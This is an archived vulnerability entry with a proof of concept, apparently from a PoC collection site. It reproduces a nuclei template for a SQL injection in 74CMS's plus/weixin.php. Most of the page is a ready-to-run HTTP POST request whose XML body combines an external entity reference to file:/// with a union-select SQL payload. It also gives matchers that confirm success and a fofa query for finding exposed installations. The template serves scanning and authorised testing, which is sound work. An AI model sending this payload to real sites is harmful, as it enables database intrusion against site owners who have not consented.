---
title: '74cms-weixin-sqli: 74CMS weixin.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 74cms
product: 74cms weixin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/74cms/74cms-weixin-sqli.yaml
biupoc_url: https://poc.biu.life/ti/hfUp02L7zJeXMkXHil9ffmEMi6Eo9Cawcf8ZrKztlt39KVaPV3VupX6BcZ8737bHQyXgMWmdtE5tpq3JWG3t2_qXEh6-Z8s
references:
- https://s4e.io/tools/74cms-weixin-php-sql-%C4%B1njection-vulnerability-scanner
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/74CMS-SQLi-with-Plus-weixin.json
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# 74cms-weixin-sqli: 74CMS weixin.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hfUp02L7zJeXMkXHil9ffmEMi6Eo9Cawcf8ZrKztlt39KVaPV3VupX6BcZ8737bHQyXgMWmdtE5tpq3JWG3t2_qXEh6-Z8s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：74cms weixin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a libxml_disable_entity_loader function to prevent XML eXternal Entity Injection, but this function needs to be customized by the user. If the user does not customize it, there will be no filtering, which leads to SQL injection vulnerabilities.

## PoC

```yaml
id: 74cms-weixin-sqli

info:
  name: 74CMS weixin.php - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    There is a libxml_disable_entity_loader function to prevent XML eXternal Entity Injection, but this function needs to be customized by the user. If the user does not customize it, there will be no filtering, which leads to SQL injection vulnerabilities.
  reference:
    - https://cn-sec.com/archives/25900.html
  classification:
    cpe: cpe:2.3:a:74cms:74cms:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="骑士-74CMS"
    product: 74cms
    vendor: 74cms
  tags: 74cms,weixin,sqli,vuln

variables:
  num: '999999999'

http:
  - raw:
      - |
        POST /plus/weixin.php?signature=da39a3ee5e6b4b0d3255bfef95601890afd80709&timestamp=&nonce= HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml

        <?xml version="1.0" encoding="utf-8"?><!DOCTYPE copyright [<!ENTITY test SYSTEM "file:///">]><xml><ToUserName>&test;</ToUserName><FromUserName>1111</FromUserName><MsgType>123</MsgType><FuncFlag>3</FuncFlag><Content>1%' union select md5({{num}})#</Content></xml>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b046d045945c3671dfcbfb02decd5f0c4a84883f49745ff85ff4f189851cbd3402202bd75ddefa2d4f2b52d1a417a62430b6f08c55f12f266fafc65186b062650ad4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_74cms-weixin-sqli-74cms-weixin-php-sql-injection.yaml`](../../pocs/2025/2025_74cms-weixin-sqli-74cms-weixin-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/74cms/74cms-weixin-sqli.yaml
- https://s4e.io/tools/74cms-weixin-php-sql-%C4%B1njection-vulnerability-scanner
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/74CMS-SQLi-with-Plus-weixin.json
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
